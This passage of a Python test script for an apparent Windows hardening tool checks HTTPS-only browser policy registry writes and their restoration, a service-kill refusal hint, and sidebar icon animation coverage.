      and "force_enabled" in _byid["https_only"]["desc"]
      and _hd.HTTPS_POLICY == [(_hd.POLICY_EDGE, "HttpsOnlyMode", "force_enabled"),
                               (_hd.POLICY_EDGE, "HttpsUpgradesEnabled", 1),
                               (_hd.POLICY_CHROME, "HttpsOnlyMode", "force_enabled")])
_tk2 = r"Software\SilverFoxSentinelTestHttps_%d" % os.getpid()
try:
    with winreg.CreateKey(winreg.HKEY_CURRENT_USER, _tk2) as _k2:
        winreg.SetValueEx(_k2, "HttpsOnlyMode", 0, winreg.REG_SZ, "allowed")
    _snap2 = _hd._reg_snap(winreg.HKEY_CURRENT_USER, _tk2, "HttpsOnlyMode")
    check("harden reg str write + snapshot restore (HttpsOnlyMode)",
          _snap2["snap"].get("value") == "allowed"
          and _hd._w_str(winreg.HKEY_CURRENT_USER, _tk2, "HttpsOnlyMode", "force_enabled")
          and _hd._r_val(winreg.HKEY_CURRENT_USER, _tk2, "HttpsOnlyMode").get("value") == "force_enabled"
          and _hd._reg_apply_snap(_snap2)
          and _hd._r_val(winreg.HKEY_CURRENT_USER, _tk2, "HttpsOnlyMode").get("value") == "allowed")
finally:
    try:
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, _tk2)
    except Exception:
        pass
check("harden https_only uses saved orig restore path", "https_only" in _hdsrc and "_https_snaps" in _hdsrc and "_https_on_ok" in _hdsrc)

# ---------------- v2027.1.2.13 服务进程拒绝提示 ----------------
print("== service process kill refusal hint ==")
_kls = open(os.path.join(DEV, "app", "winapi.py"), encoding="utf-8", errors="replace").read()
check("kill_allowed names service and gives sc stop / startup page hint",
      "def _pid_service_name" in _kls and "是 Windows 服务「" in _kls and "sc stop {svc}" in _kls
      and "启动与登录项" in _kls and "服务会话 0" in _kls)

# ---------------- v2027.1.2.14 图标悬停动效覆盖全部侧栏页签 ----------------
print("== icon hover motion coverage ==")
import re as _re_im
_im = open(os.path.join(DEV, "app", "web", "icon-motion.js"), encoding="utf-8").read()
_tabs_im = _re_im.findall(r'class="tab[^"]*"\s+data-tab="([a-z0-9_-]+)"', _h3)
_missing_im = [t for t in _tabs_im if (t + ": function") not in _im]
check("icon-motion MOTIONS covers every sidebar tab (incl. harden/vmlab)",
      len(_tabs_im) >= 10 and not _missing_im and "harden: function" in _im and "vmlab: function" in _im, (_tabs_im, _missing_im))
_vm_fn = _im[_im.index("vmlab: function"):_im.index("gear: function")]
check("vmlab motion targets prompt path (svg has rect + 2 paths; uses last path)",
      "paths[paths.length - 1]" in _vm_fn and "paths[2]" not in _vm_fn and "duration: 420" in _vm_fn)

print("\nRESULT:", "ALL PASS" if not fails else ("FAILURES: " + ", ".join(fails)))
shutil.rmtree(ROOT, ignore_errors=True)
sys.exit(1 if fails else 0)
